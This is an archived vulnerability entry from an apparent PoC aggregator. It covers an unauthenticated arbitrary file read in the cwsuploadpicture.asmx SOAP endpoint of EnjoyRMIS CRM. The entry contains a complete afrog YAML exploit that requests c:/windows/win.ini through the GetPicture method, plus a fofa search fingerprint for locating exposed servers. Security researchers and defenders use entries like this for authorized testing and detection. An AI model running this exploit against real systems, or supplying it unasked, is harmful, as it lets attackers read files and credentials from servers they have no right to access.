---
title: 'enjoycrm-cwsuploadpicture-fileread: EnjoyRMIS CRM cwsuploadpicture.asmx Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EnjoyCRM RMIS CRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/enjoycrm-cwsuploadpicture-fileread.yaml
biupoc_url: https://poc.biu.life/ti/-MyIJPgmIg0Pv_pV0tPLIP2P1eVQbL86OqKAkqH7cYXuITgZ1DvOcq1ehvnvE4dK2yJjk3EcpsSGxthR9SALBGi8UPJlweH58el7-CW3Y_hDVb_984nluGMZNVXvzHbo6Q
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%82%E6%8D%B7ERP/%E6%98%82%E6%8D%B7CRM%E7%B3%BB%E7%BB%9Fcwsuploadpicture.asmx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Nriver/wy876-POC
- https://github.com/Ice-001/POC-eeeeeeeeee-code
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://deded.de/upload/hw%E6%BC%8F%E6%B4%9E%EF%BC%88%E7%9C%9F%EF%BC%89by%20AdySec_%E5%89%AF%E6%9C%AC%20(1).xlsx
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# enjoycrm-cwsuploadpicture-fileread: EnjoyRMIS CRM cwsuploadpicture.asmx Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-MyIJPgmIg0Pv_pV0tPLIP2P1eVQbL86OqKAkqH7cYXuITgZ1DvOcq1ehvnvE4dK2yJjk3EcpsSGxthR9SALBGi8UPJlweH58el7-CW3Y_hDVb_984nluGMZNVXvzHbo6Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EnjoyCRM RMIS CRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EnjoyRMIS CRM system has a file read vulnerability in cwsuploadpicture.asmx interface.Unauthenticated attackers can read arbitrary system files through this vulnerability.fofa: body="/ClientBin/slEnjoy.App.xap"

## PoC

```yaml
id: enjoycrm-cwsuploadpicture-fileread
info:
  name: EnjoyRMIS CRM cwsuploadpicture.asmx Arbitrary File Read
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    EnjoyRMIS CRM system has a file read vulnerability in cwsuploadpicture.asmx interface.
    Unauthenticated attackers can read arbitrary system files through this vulnerability.
    fofa: body="/ClientBin/slEnjoy.App.xap"
  reference:
    - https://github.com/wy876/POC/blob/main/%E6%98%82%E6%8D%B7ERP/%E6%98%82%E6%8D%B7CRM%E7%B3%BB%E7%BB%9Fcwsuploadpicture.asmx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: enjoycrm,lfi,fileread
  created: 2024/12/30

rules:
  r0:
    request:
      method: POST
      path: /enjoyRMIS_WS/WS/Common/cwsuploadpicture.asmx
      headers:
        Content-Type: text/xml; charset=utf-8
        SOAPAction: "http://tempuri.org/GetPicture"
      body: |
        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
          <soap:Body>
            <GetPicture xmlns="http://tempuri.org/">
              <sFullFileName>c:/windows/win.ini</sFullFileName>
            </GetPicture>
          </soap:Body>
        </soap:Envelope>
    expression: response.status == 200 && response.body.bcontains(b'OyBmb3IgMTYtYml0IGFwcC')
expression: r0()
```

独立文件：[`pocs/2025/2025_enjoycrm-cwsuploadpicture-fileread-enjoyrmis-crm-cwsuploadpicture-asmx-arbitrary-file-read.yaml`](../../pocs/2025/2025_enjoycrm-cwsuploadpicture-fileread-enjoyrmis-crm-cwsuploadpicture-asmx-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/enjoycrm-cwsuploadpicture-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%82%E6%8D%B7ERP/%E6%98%82%E6%8D%B7CRM%E7%B3%BB%E7%BB%9Fcwsuploadpicture.asmx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Nriver/wy876-POC
- https://github.com/Ice-001/POC-eeeeeeeeee-code
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://deded.de/upload/hw%E6%BC%8F%E6%B4%9E%EF%BC%88%E7%9C%9F%EF%BC%89by%20AdySec_%E5%89%AF%E6%9C%AC%20(1).xlsx
- https://zhuanlan.zhihu.com/p/1932214870562047555
